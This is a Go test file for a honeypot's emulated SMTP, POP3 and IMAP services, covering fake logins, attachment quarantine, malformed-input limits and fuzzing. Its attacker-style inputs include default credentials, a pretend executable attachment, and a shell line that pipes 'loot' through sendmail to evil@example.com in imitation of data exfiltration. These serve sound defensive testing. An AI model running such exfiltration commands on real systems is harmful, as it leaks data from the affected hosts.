package mail

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/md5"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"io"
	"net/mail"
	"net/netip"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/quarantine"
	"github.com/the-it-dept/honeypot/internal/services/net/wire"
	"github.com/the-it-dept/honeypot/internal/services/net/wire/wiretest"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/world"
)

func b64(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }

func TestSMTPSession(t *testing.T) {
	d, _, stop := testkit.Deps()
	t.Cleanup(stop)
	dir := t.TempDir()
	d.Quarantine = &quarantine.Store{Dir: dir}
	c := wiretest.Dial(t, wiretest.With(t, NewSMTP, d), "smtp")
	host := d.Machine.FQDN()
	c.Ask("EHLO bot\r\n", "220 "+host+" ESMTP Postfix (Ubuntu)\r\n250-"+host+"\r\n250-PIPELINING\r\n250-SIZE 10240000\r\n250-VRFY\r\n250-ETRN\r\n250-STARTTLS\r\n250-AUTH PLAIN LOGIN CRAM-MD5\r\n250-ENHANCEDSTATUSCODES\r\n250-8BITMIME\r\n250-DSN\r\n250-SMTPUTF8\r\n250 CHUNKING\r\n")
	c.Ask("HELP\r\n", "500 5.5.2 Error: command not recognized\r\n")
	c.Ask("RCPT TO:<x@example.com>\r\n", "503 5.5.1 Error: need MAIL command\r\n")
	c.Ask("AUTH LOGIN\r\n", "334 VXNlcm5hbWU6\r\n")
	c.Ask(b64("info@example.com")+"\r\n", "334 UGFzc3dvcmQ6\r\n")
	c.Ask(b64("info123")+"\r\n", "235 2.7.0 Authentication successful\r\n")
	c.Ask("MAIL FROM:<a@example.com> SIZE=99\r\nRCPT TO:<b@example.net>\r\nRCPT TO: <c@example.net>\r\nDATA\r\n", "250 2.1.0 Ok\r\n250 2.1.5 Ok\r\n250 2.1.5 Ok\r\n354 End data with <CR><LF>.<CR><LF>\r\n")
	exe := "MZ\x90\x00 pretend"
	c.Send("Subject: =?utf-8?B?" + b64("Überweisung") + "?=\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Type: text/plain\r\n\r\nhello\r\n..dot\n.\nstill going\r\n--b\r\nContent-Type: application/octet-stream; name=\"invoice.exe\"\r\nContent-Transfer-Encoding: base64\r\n\r\n" + b64(exe) + "\r\n--b--\r\n.\r\n")
	if got := c.Until("\r\n"); !strings.HasPrefix(got, "250 2.0.0 Ok: queued as ") {
		t.Fatalf("%q", got)
	}
	c.Ask("QUIT\r\n", "221 2.0.0 Bye\r\n")
	ev := c.End()
	wiretest.Login(t, ev, "info@example.com", "info123")
	m := wiretest.Find(t, ev, "mail.message", nil)
	if m.Data["subject"] != "Überweisung" || len(m.Data["to"].([]string)) != 2 || !strings.Contains(m.Data["body"].(string), `\r\n.dot\n.\nstill going`) {
		t.Errorf("%+v", m.Data)
	}
	wiretest.Find(t, ev, event.Forward, func(e event.Event) bool { return e.Data["target"] == "b@example.net, c@example.net" })
	up := wiretest.Find(t, ev, event.FileUpload, nil)
	if up.File != "invoice.exe" || int(up.Size) != len(exe) || up.Data["saved"] != true {
		t.Errorf("%+v", up)
	}
	found := false
	_ = filepath.Walk(dir, func(p string, _ os.FileInfo, _ error) error {
		found = found || strings.Contains(p, up.SHA256)
		return nil
	})
	if !found {
		t.Error("the attachment is not in the quarantine")
	}
}

func TestSMTPAuth(t *testing.T) {
	s := wiretest.Make(t, NewSMTP)
	c := wiretest.Dial(t, s, "smtp")
	c.Until("\r\n")
	c.Ask("AUTH PLAIN "+b64("\x00root\x00toor")+"\r\n", "235 2.7.0 Authentication successful\r\n")
	wiretest.Login(t, c.End(), "root", "toor")
	c = wiretest.Dial(t, s, "smtp")
	c.Until("\r\n")
	c.Ask("AUTH PLAIN !!!\r\n", "535 5.7.8 Error: authentication failed: Invalid base64 data\r\n")
	c.Ask("AUTH CRAM-MD5\r\n", "334 ")
	ch, _ := base64.StdEncoding.DecodeString(strings.TrimSpace(c.Until("\r\n")))
	h := hmac.New(md5.New, []byte("secret"))
	h.Write(ch)
	c.Ask(b64("bob "+hex.EncodeToString(h.Sum(nil)))+"\r\n", "235 2.7.0 Authentication successful\r\n")
	wiretest.Login(t, c.End(), "bob", "secret")
}

func TestStartTLS(t *testing.T) {
	c := wiretest.Dial(t, wiretest.Make(t, NewSMTP), "smtp")
	c.Until("\r\n")
	c.Ask("STARTTLS\r\n", "220 2.0.0 Ready to start TLS\r\n")
	tc := tls.Client(c.Conn, &tls.Config{InsecureSkipVerify: true}) //nolint:gosec // a test
	_, _ = io.WriteString(tc, "EHLO x\r\nQUIT\r\n")
	b, _ := io.ReadAll(tc)
	if !strings.HasSuffix(string(b), "221 2.0.0 Bye\r\n") || strings.Contains(string(b), "STARTTLS") {
		t.Errorf("%q", b)
	}
	c.End()
	c = wiretest.Dial(t, wiretest.Make(t, NewIMAP, "tls", "implicit"), "imap")
	tc = tls.Client(c.Conn, &tls.Config{InsecureSkipVerify: true}) //nolint:gosec // a test
	b = make([]byte, 5)
	if _, _ = io.ReadFull(tc, b); string(b) != "* OK " {
		t.Errorf("%q", b)
	}
	c.End()
}

func TestSMTPLimits(t *testing.T) {
	s := wiretest.Make(t, NewSMTP)
	c := wiretest.Dial(t, s, "smtp")
	c.Until("\r\n")
	c.Ask("MAIL FROM:<>\r\nRCPT TO:<x@example.com>\r\nDATA\r\n", "250 2.1.0 Ok\r\n250 2.1.5 Ok\r\n354 End data with <CR><LF>.<CR><LF>\r\n")
	big := strings.Repeat(strings.Repeat("x", 99998)+"\r\n", 110)
	c.Ask(big+".\r\n", "552 5.3.4 Message size exceeds fixed limit\r\n")
	c.Ask("NOOP\r\n", "250 2.0.0 Ok\r\n")
	c.End()
	c = wiretest.Dial(t, s, "smtp")
	c.Send(strings.Repeat("WHAT\r\n", 30))
	if got := c.All(); strings.Count(got, "\n") != 22 || !strings.Contains(got, "421 4.7.0 ") {
		t.Errorf("%q", got)
	}
	c.End()
	in := "MAIL FROM:<a>\r\nRCPT TO:<b>\r\n"
	wiretest.Junk(t, s, "AUTH PLAIN\r\n", in+"DATA\r\nx", in+"BDAT 99999999 LAST\r\n", in+"BDAT -1\r\n", in+"BDAT 9000000\r\nx", in+"DATA\r\nContent-Type: multipart/mixed; boundary=\"\"\r\n\r\n--\r\n.\r\n", "MAIL FROM:<", "RCPT\r\nMAIL\r\nBDAT\r\nAUTH\r\n")
}

// Hostile nesting ends, and a part that is not what it says does no harm.
func TestAttachments(t *testing.T) {
	msg := "x"
	for range 50 {
		msg = "Content-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\n" + msg + "\r\n--b--\r\n"
	}
	msg = "Content-Type: multipart/mixed; boundary=b\r\n\r\n" + strings.Repeat("--b\r\nContent-Disposition: attachment\r\nContent-Transfer-Encoding: base64\r\n\r\n!!\r\n", 100) + msg
	m, err := mail.ReadMessage(strings.NewReader(msg))
	if err != nil {
		t.Fatal(err)
	}
	n := 0
	if got := attachments(m.Header.Get("Content-Type"), "", "", m.Body, 0, &n); len(got) > maxParts {
		t.Errorf("%d parts", len(got))
	}
}

func TestPOP3(t *testing.T) {
	c := wiretest.Dial(t, wiretest.Make(t, NewPOP3), "pop3")
	c.Ask("CAPA\r\n", "+OK Dovecot (Ubuntu) ready.\r\n+OK\r\nCAPA\r\nTOP\r\nUIDL\r\nRESP-CODES\r\nPIPELINING\r\nAUTH-RESP-CODE\r\nSTLS\r\nUSER\r\nSASL PLAIN LOGIN\r\n.\r\n")
	c.Ask("STAT\r\n", "-ERR Unknown command.\r\n")
	c.Ask("USER mlops\r\nPASS a b\r\n", "+OK\r\n+OK Logged in.\r\n")
	c.Ask("STAT\r\n", "+OK 3 ")
	c.Until("\r\n")
	c.Send("RETR 2\r\n")
	got := c.Until("\r\n.\r\n")
	if !strings.Contains(got, "postgres   gateway / ") || !strings.Contains(got, "\r\nTo: mlops@") {
		t.Errorf("%q", got)
	}
	if m, err := mail.ReadMessage(strings.NewReader(got[strings.Index(got, "\r\n")+2:])); err != nil {
		t.Error(err)
	} else if at, err := m.Header.Date(); err != nil || at.After(testkit.Now) {
		t.Errorf("dated %v: %v", at, err)
	}
	c.Ask("DELE 1\r\nLIST 1\r\nTOP 2 0\r\n", "+OK Marked to be deleted.\r\n-ERR There's no message 1.\r\n+OK\r\n")
	c.Until("\r\n\r\n.\r\n")
	c.Ask("QUIT\r\n", "+OK Logging out, messages deleted.\r\n")
	wiretest.Login(t, c.End(), "mlops", "a b")
	wiretest.Junk(t, wiretest.Make(t, NewPOP3), "USER a\r\nPASS b\r\nRETR 99999999999999999999\r\nRETR -1\r\nTOP 1 -1\r\nTOP\r\nDELE\r\nUIDL 7\r\n", "AUTH PLAIN\r\n", "AUTH\r\nAUTH X\r\n")
}

func TestIMAP(t *testing.T) {
	d, _, stop := testkit.Deps()
	t.Cleanup(stop)
	host := d.Machine
	c := wiretest.Dial(t, wiretest.Make(t, NewIMAP), "imap")
	c.Until("ready.\r\n")
	c.Ask("a1 FETCH 1 ALL\r\n", "a1 BAD Error in IMAP command received by server.\r\n")
	c.Ask("a2 LOGIN {5}\r\n", "+ OK\r\n")
	c.Ask("admin \"pass \\\"word\"\r\n", "* CAPABILITY IMAP4rev1 ")
	c.Until("a2 OK Logged in\r\n")
	c.Ask("a3 LIST \"\" \"*\"\r\n", `* LIST (\HasNoChildren) "/" INBOX`+"\r\n")
	c.Until("a3 OK List completed (0.001 + 0.000 secs).\r\n")
	c.Ask("a4 SELECT inbox\r\n", `* FLAGS (\Answered \Flagged \Deleted \Seen \Draft)`+"\r\n")
	if got := c.Until("a4 OK [READ-WRITE] Select completed (0.002 + 0.000 + 0.001 secs).\r\n"); !strings.Contains(got, "* 3 EXISTS\r\n") {
		t.Errorf("%q", got)
	}
	c.Ask("a5 SEARCH BODY \"registry\"\r\n", "* SEARCH 2 3\r\na5 OK ")
	c.Until("\r\n")
	c.Send("a6 FETCH 2 (FLAGS BODY.PEEK[HEADER.FIELDS (SUBJECT)] BODY[TEXT]<0.2>)\r\n")
	if got := c.Until("a6 OK"); !strings.HasPrefix(got, "* 2 FETCH (FLAGS () BODY[HEADER.FIELDS (SUBJECT)] {") || !strings.Contains(got, "BODY[TEXT]<0> {2}\r\nHi)") {
		t.Errorf("%q", got)
	}
	c.Until("\r\n")
	c.Send("a7 UID FETCH 1:* (ENVELOPE BODYSTRUCTURE RFC822.SIZE)\r\n")
	if got := c.Until("a7 OK"); strings.Count(got, "UID ") != 3 || !strings.Contains(got, `(("Alertmanager" NIL "alertmanager" "`+host.Story.Host("monitor")+`.`) {
		t.Errorf("%q", got)
	}
	c.Until("\r\n")
	c.Ask("a8 STORE 1 +FLAGS (\\Deleted)\r\na9 EXPUNGE\r\n", "* 1 FETCH (FLAGS (\\Deleted))\r\na8 OK Store completed (0.001 + 0.000 secs).\r\n* 1 EXPUNGE\r\n")
	c.Until("a9 OK Expunge completed (0.001 + 0.000 secs).\r\n")
	c.Ask("b1 LOGOUT\r\n", "* BYE Logging out\r\nb1 OK ")
	ev := c.End()
	wiretest.Login(t, ev, "admin", `pass "word`)
	in := "a LOGIN x y\r\na SELECT INBOX\r\n"
	wiretest.Junk(t, wiretest.Make(t, NewIMAP), "a LOGIN {99999999999}\r\n", "a LOGIN {2000000}\r\n", "a LOGIN {5+}\r\nab", in+"a FETCH 1:99999999999999999999 (BODY[]<9999999.9>)\r\n", in+"a STORE\r\na SEARCH\r\na UID\r\na FETCH\r\na STATUS\r\na SEARCH HEADER\r\na APPEND\r\n", in+"a SEARCH "+strings.Repeat("(", 5000)+"\r\n", in+"a FETCH 0 BODY["+strings.Repeat("[", 5000)+"\r\n", "a AUTHENTICATE PLAIN =\r\n", in+"a IDLE\r\n")
}

// TestMailStays follows a message through all three services, and over a restart.
func TestMailStays(t *testing.T) {
	d, _, stop := testkit.Deps()
	t.Cleanup(stop)
	pop := func(s any, script string, want ...string) {
		t.Helper()
		c := wiretest.Dial(t, s, "pop3")
		c.Send("USER root\r\nPASS toor\r\n" + script + "QUIT\r\n")
		got := c.All()
		for _, w := range want {
			if !strings.Contains(got, w) {
				t.Errorf("no %q in %q", w, got[max(0, len(got)-1500):])
			}
		}
		c.End()
	}
	imap := func(s any, script string, want ...string) string {
		t.Helper()
		c := wiretest.Dial(t, s, "imap")
		c.Send("a LOGIN root toor\r\n" + script + "z LOGOUT\r\n")
		got := c.All()
		for _, w := range want {
			if !strings.Contains(got, w) {
				t.Errorf("no %q in %q", w, got[max(0, len(got)-1500):])
			}
		}
		c.End()
		return got
	}
	again := wiretest.Restart(t, NewSMTP, d, func(s any) {
		c := wiretest.Dial(t, s, "smtp")
		c.Send("EHLO bot\r\nMAIL FROM:<me@example.com>\r\nRCPT TO:<root@localhost>\r\nRCPT TO:<root+x@" + d.Machine.FQDN() + ">\r\nRCPT TO:<you@example.net>\r\nDATA\r\nFrom: \"Me, or\" <me@example.com>\r\nSubject: is it =?utf-8?Q?there?=\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\n\r\nhello\r\n--b\r\nContent-Type: text/x-sh; name=x.sh\r\nContent-Disposition: attachment; filename=x.sh\r\n\r\nid\r\n--b--\r\n.\r\nQUIT\r\n")
		c.All()
		c.End()
		p := wiretest.With(t, NewPOP3, d)
		pop(p, "STAT\r\nRETR 4\r\nDELE 1\r\n", "+OK 4 ", "Return-Path: <me@example.com>\r\nX-Original-To: root@", "(Postfix) with ESMTP id ", "\r\nhello\r\n")
		pop(p, "STAT\r\nTOP 3 0\r\n", "+OK 3 ", "Subject: is it =?utf-8?Q?there?=")
		i := wiretest.With(t, NewIMAP, d)
		got := imap(i, "b CREATE \"My Box/1\"\r\nc APPEND INBOX (\\Seen \\Flagged) \"01-Jan-2026 10:00:00 +0000\" {23+}\r\nSubject: needle\r\n\r\nabcd\r\ne SELECT INBOX\r\nf SEARCH SUBJECT needle\r\ng SEARCH FLAGGED\r\nh FETCH 3 (BODYSTRUCTURE ENVELOPE BODY[2])\r\ni COPY 4 \"My Box/1\"\r\nj COPY 4 nowhere\r\nk MOVE 2 Trash\r\nl LIST \"\" \"*\"\r\nm RENAME Drafts Old\r\n",
			"b OK Create completed", "* 4 EXISTS", "* SEARCH 4\r\nf", "* SEARCH 4\r\ng", `BODYSTRUCTURE (("text" "plain" ("charset" "us-ascii") NIL NIL "7bit" 5 0 NIL NIL NIL NIL)("text" "x-sh" ("name" "x.sh") NIL NIL "7bit" 2 0 NIL ("attachment" ("filename" "x.sh")) NIL NIL) "mixed" ("boundary" "b") NIL NIL NIL)`,
			`"is it =?utf-8?Q?there?=" (("Me, or" NIL "me" "example.com"))`, "BODY[2] {2}\r\nid)", " 1] Copy completed", "j NO [TRYCREATE] Mailbox doesn't exist: nowhere", "Moved UIDs.\r\n* 2 EXPUNGE\r\nk OK Move completed", `* LIST (\HasNoChildren) "/" "My Box/1"`, "m OK Rename completed")
		_, next, _ := strings.Cut(got, "[UIDNEXT ")
		_, made, _ := strings.Cut(got, "[APPENDUID ")
		next, _, _ = strings.Cut(next, "]")
		made, _, _ = strings.Cut(made, "]")
		a, _ := strconv.Atoi(next)
		if b, _ := strconv.Atoi(made[strings.LastIndex(made, " ")+1:]); a != b+1 || a < 40 {
			t.Errorf("the UID is %q, and the next one %q", made, next)
		}
	})
	restarted := again.(*smtp).d // a new machine as far as the process knows
	i := wiretest.With(t, NewIMAP, restarted)
	imap(i, "b STATUS INBOX (MESSAGES)\r\nc STATUS Trash (MESSAGES)\r\nd STATUS \"My Box/1\" (MESSAGES)\r\ne STATUS Old (UNSEEN)\r\nf SELECT INBOX\r\ng SEARCH FLAGGED\r\nh STORE 3 +FLAGS (\\Deleted)\r\ni CLOSE\r\n", "INBOX (MESSAGES 3)", "Trash (MESSAGES 1)", `"My Box/1" (MESSAGES 1)`, "* STATUS Old (UNSEEN 0)", "* SEARCH 3\r\n", "i OK Close")
	imap(i, "b STATUS INBOX (MESSAGES)\r\n", "INBOX (MESSAGES 2)")
	// The first password was right, so another is not.
	c := wiretest.Dial(t, i, "imap")
	c.Until("ready.\r\n")
	c.Ask("a LOGIN root other\r\n", "a NO [AUTHENTICATIONFAILED] Authentication failed.\r\n")
	c.End()
}

func TestLike(t *testing.T) {
	for _, c := range []struct {
		pattern, name string
		want          bool
	}{{"*", "a/b", true}, {"%", "a/b", false}, {"%", "a", true}, {"a/%", "a/b", true}, {"inbox", "INBOX", true}, {"S*t", "Sent", true}, {"S", "Sent", false}, {"", "Sent", false}} {
		if like(c.pattern, c.name) != c.want {
			t.Errorf("%q and %q", c.pattern, c.name)
		}
	}
}

func FuzzLoad(f *testing.F) {
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	f.Add([]byte(`{"root":[{"Name":"SU5CT1g=","Valid":1,"Next":9,"Messages":[{"UID":1,"Bait":1,"Flags":["XFNlZW4="]},{"UID":3,"At":5,"Text":"YTogYg0KDQpj"}]}]}`))
	f.Fuzz(func(_ *testing.T, b []byte) {
		all := &wire.Sources[*post]{New: func(q *wire.Quota) *post { return &post{m: d.Machine, q: q, users: map[string]*box{}} }}
		p := all.For(netip.MustParseAddr("127.0.0.1"))
		p.Load(b)
		x := &imapConn{imap: &imap{d, all}, c: &svc.Conn{Sess: svc.NewSession(d.Bus, "imap", netip.MustParseAddrPort("127.0.0.1:1"), 143)}}
		x.open("a", "root")
		for _, l := range []string{"SELECT INBOX", "FETCH 1:* (FULL BODYSTRUCTURE BODY[1])", `LIST "" *`, "COPY 1:* Trash", "EXPUNGE"} {
			tok := tokens(nil, l)
			x.command(context.Background(), l, "a", tok[0].s, tok[1:])
		}
		p.Load(p.Save())
	})
}

func fuzz(f *testing.F, make svc.Factory, seeds ...string) {
	f.Helper()
	for _, s := range seeds {
		f.Add([]byte(s))
	}
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	s, _ := make(d)
	f.Fuzz(func(t *testing.T, b []byte) { wiretest.Script(t, s, b) })
}

func FuzzSMTP(f *testing.F) {
	fuzz(f, NewSMTP, "EHLO x\r\nMAIL FROM:<a@b>\r\nRCPT TO:<c@d>\r\nDATA\r\nSubject: x\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Disposition: attachment; filename=x\r\n\r\ny\r\n--b--\r\n.\r\nQUIT\r\n",
		"AUTH PLAIN AGEAYg==\r\n", "AUTH LOGIN\r\nYQ==\r\nYg==\r\n", "AUTH CRAM-MD5\r\nYSBi\r\n", "MAIL FROM:<a>\r\nRCPT TO:<b>\r\nBDAT 3\r\nabcBDAT 0 LAST\r\n")
}

func FuzzPOP3(f *testing.F) {
	fuzz(f, NewPOP3, "USER a\r\nPASS b\r\nLIST\r\nUIDL 1\r\nTOP 1 2\r\nRETR 2\r\nDELE 3\r\nRSET\r\n", "AUTH PLAIN AGEAYg==\r\n")
}

func FuzzIMAP(f *testing.F) {
	in := "a LOGIN x y\r\na SELECT INBOX\r\n"
	fuzz(f, NewIMAP, in+"a FETCH 1:* (FULL BODY[1]<1.2> BODY.PEEK[HEADER.FIELDS.NOT (TO)])\r\n", in+"a UID SEARCH UID 1:* SINCE 1-Jan-2026 HEADER To x\r\na UID STORE 1:* FLAGS \\Seen\r\na CLOSE\r\n", "a LOGIN {1}\r\nx {1+}\r\ny\r\na STATUS INBOX (MESSAGES UIDNEXT)\r\na APPEND INBOX {3+}\r\nabc\r\n", in+"a IDLE\r\nDONE\r\na LIST \"\" %\r\n",
		in+"a CREATE a/b\r\na COPY 1:2 a/b\r\na MOVE 1 Trash\r\na RENAME a c\r\na RENAME INBOX d\r\na DELETE a/b\r\na UID EXPUNGE 1:*\r\na APPEND INBOX (\\Seen) {9+}\r\na: b\r\n\r\nc\r\na UID STORE 1:* -FLAGS.SILENT (\\Seen x)\r\n")
}

// What IMAP shows is on the machine: a file for each user, a log, a unit, and the programs that come with Postfix.
func TestMailIsOnTheMachine(t *testing.T) {
	t.Cleanup(world.Expose(world.Ports{TCP: map[uint16]string{22: "ssh", 25: "smtp", 143: "imap"}}))
	d, mem, stop := testkit.Deps()
	t.Cleanup(stop)
	src := netip.MustParseAddrPort("127.0.0.1:40000")
	sh := func(line string, want ...string) {
		t.Helper()
		var out bytes.Buffer
		ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
		defer cancel()
		shell.New(shell.Options{Deps: d, Sess: svc.NewSession(d.Bus, "ssh", src, 22), User: "root", Stdin: strings.NewReader(""), Stdout: &out, Stderr: &out}).Run(ctx, line)
		for _, w := range want {
			if !strings.Contains(out.String(), w) {
				t.Errorf("%s: no %q in\n%s", line, w, out.String())
			}
		}
	}
	sh("grep -c '^From ' /var/mail/root; ls -l /var/mail/root; ls -l /var/log/mail.log", "3\n-rw------- 1 root mail ", "-rw-r----- 1 syslog adm 0 ")
	c := wiretest.Dial(t, wiretest.With(t, NewSMTP, d), "smtp")
	c.Send("EHLO bot\r\nMAIL FROM:<me@example.com>\r\nRCPT TO:<root@localhost>\r\nDATA\r\nSubject: here\r\n\r\nFrom me\r\n.\r\nQUIT\r\n")
	c.All()
	c.End()
	sh("tail -4 /var/mail/root; cat /var/log/mail.log", "Subject: here\n\n>From me\n", "postfix/smtpd[", ": client=unknown[", "status=sent (delivered to mailbox)", ": removed\n")
	i := wiretest.Dial(t, wiretest.With(t, NewIMAP, d), "imap")
	i.Send("a LOGIN root toor\r\nb SELECT INBOX\r\nc STORE 1:3 +FLAGS (\\Deleted)\r\nd EXPUNGE\r\ne LOGOUT\r\n")
	i.All()
	i.End()
	sh("grep -c '^From ' /var/mail/root; systemctl status postfix; systemctl is-active postfix postfix@-", "1\n", "Postfix Mail Transport Agent", "Active: active (exited)", "active\nactive\n")
	sh("postconf mail_version myorigin; postconf -n | grep ^inet_i; postconf -e relayhost=x.example; postconf -h relayhost; mailq; postfix status", "mail_version = 3.8.6\nmyorigin = $myhostname\ninet_interfaces = all\nx.example\nMail queue is empty\n", "is running: PID: ")
	sh("printf 'Subject: loot\\n\\nhost up\\n' | sendmail root evil@example.com; tail -5 /var/mail/root; grep -c pickup /var/log/mail.log", "Subject: loot\n\nhost up\n", "\n1\n")
	stop()
	seen := false
	for _, e := range mem.Events() {
		seen = seen || e.Data["tool"] == "sendmail" && e.Data["to"] == "root evil@example.com" && strings.Contains(e.Data["message"].(string), "host up")
	}
	if !seen {
		t.Error("a message from the shell was not recorded")
	}
}
